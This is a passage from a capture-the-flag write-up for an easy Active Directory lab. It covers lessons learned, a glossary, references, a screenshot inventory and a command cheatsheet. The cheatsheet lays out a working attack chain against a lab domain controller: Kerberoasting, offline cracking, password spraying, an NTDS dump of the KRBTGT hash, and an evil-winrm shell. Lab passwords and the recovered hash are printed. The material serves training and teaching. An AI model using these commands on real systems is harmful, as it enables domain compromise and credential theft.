4. **Password reuse is the real vulnerability.** The crack itself gave access to a service account. The same password also authenticated as a privileged account. One password, two accounts, and a path to severe domain compromise.
5. **Look at dates, not just names.** The 12-second gap between `ATHENA_SVC` and `athena.t0` password dates was the clue that they were created together — and therefore probably share a password. Timestamps are evidence.
6. **Tools fail; methodology does not.** BloodHound failed on LDAPS. The lab was still completed, because the methodology had another path (Kerberoasting) that did not depend on it. Always have a Plan B, and always read the error message properly.
7. **Validate everything.** The cracked password was tested before being trusted; the spray result was *not* trusted, because it looked wrong. A `[+]` in your terminal is not proof until you understand what it means.
8. **Document as you go.** Every screenshot in this write-up was taken during the work — that is why this document can show exact commands, exact outputs and exact hashes instead of reconstructed memories.

---

## 12. Technical Glossary

| Term | Simple meaning |
|---|---|
| Active Directory (AD) | Microsoft's system for managing users, computers, groups and permissions centrally. |
| BloodHound | A tool that maps AD relationships and finds attack paths to Domain Admin. |
| DCSync | Abusing replication rights to ask a DC for password hashes over the network. |
| Domain Controller (DC) | The server holding the AD database (`NTDS.dit`). |
| Enumeration | Collecting detailed information about a target (users, shares, services). |
| Golden Ticket | A forged Kerberos ticket made with the stolen KRBTGT hash; impersonates any user. |
| Kerberoasting | Requesting a service account's Kerberos ticket and cracking it offline. |
| Kerberos | The authentication protocol of Active Directory (tickets, not passwords, cross the network). |
| KRBTGT | The built-in account whose hash signs all Kerberos tickets in a domain. |
| LDAPS | LDAP over TLS (encrypted LDAP), normally port 636. |
| NTLM hash | Windows' stored form of a password (32 hex characters). |
| NTDS.dit | The AD database file on a DC, containing all user password hashes. |
| Password spraying | Trying one password against many usernames to avoid lockouts. |
| Privilege escalation | Gaining higher permissions than your current account has. |
| RC4 / etype 23 | An older, fast Kerberos encryption type — quick to crack offline. |
| SMB | The Windows file-sharing protocol (port 445). |
| SPN | Service Principal Name — the label tying a service to the account that runs it. |
| TGS / TGT | Ticket-Granting Service ticket / Ticket-Granting Ticket (Kerberos tickets). |
| TTL | Time To Live — a packet counter that may provide a rough OS clue; defaults vary and each router hop can reduce the value. |
| VPN | Virtual Private Network — an encrypted tunnel into another network. |
| WinRM | Windows Remote Management — remote administration over HTTP(S), port 5985. |

---

## 13. Command Reference / Cheatsheet

Commands used or shown during the lab are listed below in sequence. The final `grep` command was printed by NetExec as a suggestion; it was **not shown being executed**. Copy and adapt commands only inside systems you are explicitly authorised to test.

```bash
# 1. Connect to the lab VPN
sudo openvpn --config challenge_lab_martin.ovpn

# 2. Check the target is alive (5 packets, then stop)
ping -c 5 10.1.159.205

# 3. Service + version scan with default NSE scripts
nmap -sV -sC 10.1.159.205

# 4. List SMB shares as a low-privilege user
sudo nxc smb 10.1.159.205 -u 'mprice' -p '*martini*' --shares

# 5. Attempt BloodHound collection over LDAP (FAILED in this lab — see Section 9)
nxc ldap 10.1.159.205 -u 'mprice' -p '*martini*' --bloodhound \
    --collection All --dns-server 10.1.159.205

# 6. Kerberoast — request TGS tickets, save hashes to output.txt
nxc ldap 10.1.159.205 -u 'mprice' -p '*martini*' \
    --kerberoasting output.txt --dns-server 10.1.159.205

# 7. Crack the TGS hash offline with rockyou.txt
john output.txt --wordlist=/usr/share/wordlists/rockyou.txt

# 8. Validate the cracked password as the service account
nxc smb 10.1.159.205 -u 'ATHENA_SVC' -p '1dirtymartini' --shares

# 9. Enumerate domain users
nxc smb 10.1.159.205 -u 'ATHENA_SVC' -p '1dirtymartini' --users

# 10. Spray the cracked password across a user list
#     (verify users.txt exists first: ls users.txt && cat users.txt)
nxc smb 10.1.159.205 -u users.txt -p '1dirtymartini' \
    --continue-on-success --dns-server 10.1.159.205

# 11. Dump the KRBTGT hash via NTDS as the privileged account
nxc smb 10.1.159.205 -u 'athena.t0' -p '1dirtymartini' --ntds --user krbtgt

# NetExec suggestion shown in the output (not executed in the screenshots): list enabled accounts
grep -iv disabled /home/goraya000/.nxc/logs/ntds_DC01_10.1.159.205_2026-12-01_155517.ntds \
    | cut -d ':' -f1
```

### Useful follow-ups not used in this lab (for further learning)

```bash
# Show a password John has already cracked
john output.txt --show

# Try the same hash with Hashcat (mode 13100 = Kerberos 5 TGS-REP etype 23)
hashcat -m 13100 output.txt /usr/share/wordlists/rockyou.txt

# WinRM shell as a Remote Management User (ATHENA_SVC is in that group)
evil-winrm -i 10.1.159.205 -u ATHENA_SVC -p '1dirtymartini'
```

---

## 14. References and Further Learning

> These references were used to **verify terminology and lab context** (platform, lab name and difficulty, standard attack-path names). The walkthrough itself is built only from the author's screenshots — no online walkthrough was followed or copied.

1. **Hack Smarter — Challenge Lab: MartiniAD (Easy).** Platform listing: *"This is a Easy Active Directory challenge lab."* — `https://www.hacksmarter.org/bundles/e8d6e689-ec8c-4c24-96cb-46fc76a78f5d` (course catalogue entry for MartiniAD). Lab page visited during the lab: `hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b/take`.
2. **Hack Smarter Labs — MartiniAD walkthrough (Wirehawk Security).** Community walkthrough linked from the lab page itself: `https://blog.wirehawksecurity.com/posts/martiniad/` — confirms the lab scenario (Martini Bars, black-box internal test, VPN access, no credentials) and the attack path (guest SMB → Kerberoasting → password spray → NTDS dump for the krbtgt hash). Consulted for terminology verification only.
3. **Nmap documentation** — service/version detection (`-sV`) and NSE default scripts (`-sC`): `https://nmap.org/book/man-briefoptions.html`.
4. **NetExec documentation** — SMB/LDAP modules, `--shares`, `--users`, `--bloodhound`, `--kerberoasting`, `--ntds`: `https://www.netexec.wiki/`.
5. **John the Ripper documentation** — wordlist cracking and the `--show` option: `https://www.openwall.com/john/doc/`.
6. **Microsoft — KRBTGT account and Golden Tickets / credential theft.** Microsoft Learn: *"KRBTGT account"* and guidance on resetting the KRBTGT password twice after a compromise: `https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/krbtgt-account`.
7. **Microsoft — LDAP signing requirements** (LDAP signing policy and secure client connection requirements): `https://learn.microsoft.com/en-us/troubleshoot/windows-server/identity/ldap-signing-requirements`.
8. **BloodHound documentation** — collectors and attack-path analysis: `https://bloodhound.readthedocs.io/`.
9. **MITRE ATT&CK** — Kerberoasting (T1558.003: *Steal or Forge Kerberos Tickets: Kerberoasting*), DCSync (T1003.006: *OS Credential Dumping: DCSync*), Valid Accounts (T1078): `https://attack.mitre.org/`.

---

## Appendix A — Screenshot Inventory

All 13 files from `hacksmarter.zip` (`Screenshots/`), in chronological order. **12 are unique; 1 is a byte-identical duplicate.**

| # | File (in `screenshots/`) | Time | Step | Content |
|---|---|---|---|---|
| 1 | `01-vpn-connection.png` | 17:20:47 | Step 1 | `sudo openvpn --config challenge_lab_martin.ovpn` — tunnel up, `Initialization Sequence Completed` |
| 2 | `02-lab-target-running.png` | 17:21:21 | Step 2 | Hack Smarter page: MartiniAD Running, `10.1.159.205`, sidebar + KRBTGT question |
| 3 | `03-ping-connectivity.png` | 17:21:57 | Step 3 | `ping -c 5 10.1.159.205` — 5/5 replies, 0% loss, TTL 126 |
| 4 | `04-nmap-service-enumeration.png` | 17:22:23 | Step 4 | `nmap -sV -sC 10.1.159.205` — 13 open ports, domain `DRY.MARTINI.BARS`, host `DC01` |
| 5 | `05-smb-share-enumeration.png` | 17:22:56 | Step 5 | `nxc smb … -u 'mprice' -p '*martini*' --shares` — `notes` READ,WRITE |
| 6 | `06-bloodhound-ldaps-error.png` | 17:23:21 | Step 6 | `nxc ldap … --bloodhound --collection All` — **failed**, LDAPS `[Errno 104] Connection reset by peer` |
| 7 | `07-kerberoasting-athena-svc.png` | 17:23:39 | Step 7 | `nxc ldap … --kerberoasting output.txt` — `ATHENA_SVC`, `$krb5tgs$23$` hash saved |
| 8 | `08-john-password-crack.png` | 17:23:50 | Step 8 | `john output.txt --wordlist=/usr/share/wordlists/rockyou.txt` — `1dirtymartini`, 9 seconds |
| 9 | `09-athena-svc-login-validation.png` | 17:24:05 | Step 9 | `nxc smb … -u 'ATHENA_SVC' -p '1dirtymartini' --shares` — login works |
| 10 | `10-domain-user-enumeration.png` | 17:24:18 | Step 10 | `nxc smb … -u 'ATHENA_SVC' -p '1dirtymartini' --users` — 6 users listed |
| 11 | `11-password-spray-inconclusive.png` | 17:24:37 | Step 11 | `nxc smb … -u users.txt -p '1dirtymartini' --continue-on-success` — inconclusive result |
| 12 | `12-ntds-krbtgt-hash.png` | 17:24:46 | Step 12 | `nxc smb … -u 'athena.t0' -p '1dirtymartini' --ntds --user krbtgt` — KRBTGT hash recovered |
| 13 | `Screenshot From 2026-12-01 17-24-46 (Copy).png` | 17:24:46 | — | **Byte-identical duplicate of #12** (same SHA-256); retained in the source ZIP but omitted from this repository package. |

---

## Appendix B — Verification & Honesty Notes

This appendix records what this write-up can and cannot prove, so a recruiter or reader can trust exactly what it says.

**Verified from the screenshots (primary evidence):**

- VPN connection, target IP, all commands, all tool outputs, all usernames, passwords, ports, dates and hashes quoted in Sections 7–8.
- Lab name and difficulty — **Challenge Lab: MartiniAD (Easy)** — visible on the platform page (Figure 2) and confirmed in Hack Smarter's course listing.
- The final answer: KRBTGT NT hash `22cbc290e07668629c8d0812662a9c51` (Figure 12).
- The BloodHound failure and the inconclusive spray result, reported as they appeared.

**Verified from external sources (terminology/context only):**

- MartiniAD is an Easy Active Directory lab on Hack Smarter; the scenario (Martini Bars, black-box internal test, VPN access, no credentials) and the standard attack path (guest SMB → Kerberoasting → password spray/reuse → NTDS dump for krbtgt) are consistent across independent public write-ups of this lab.
- The LDAPS/Kerberos workaround for the BloodHound failure is documented in public write-ups of this same lab (get a TGT, then collect with Kerberos authentication). It was **not** attempted in this session and is labelled as such.

**Not evidenced in the screenshots (stated as gaps, not filled in):**

1. **How the `mprice` / `*martini*` credentials were obtained.** The screenshots begin with them already in use. Public lab documentation says guest access to the `notes` share exposes them, but that step was not captured here — it is not presented as observed work.
2. **Whether `users.txt` existed or what it contained.** The spray in Step 11 shows no per-user results; the password-reuse finding rests on the direct `athena.t0` login in Step 12.
3. **The full text of the lab question** (*"What is the KRBTGT NT Ha…"* is cut off in Figure 2). The objective is stated from the visible fragment plus the completed work.
4. **No WinRM/RDP login, no BloodHound graph, no Golden Ticket creation/use, and no flag submission** appears in the screenshots — none is claimed.
5. **The full Kerberos TGS hash** is shown only partially in this write-up (Section 7, Step 7); the author reports that the complete value was saved in `output.txt`. The platform screenshot consistently shows the lab name as *MartiniAD*.

**What was deliberately not included:**

- No other person's walkthrough was copied; no online solution replaced the author's findings. Where public write-ups were consulted, it was only to verify names and terminology.
- No findings, outputs or screenshots were invented. Every command in Section 13 is a command visible in the screenshots, plus clearly labelled follow-ups that were *not* run.

---

*— End of write-up —*

*Author: Muhammad Shafiq Goraya · Hack Smarter Christmas, Day 1 — MartiniAD (Easy) · 1 December 2026*
*All work performed on the authorised Hack Smarter lab machine `10.1.159.205`. Do not use these techniques against systems you are not authorised to test.*
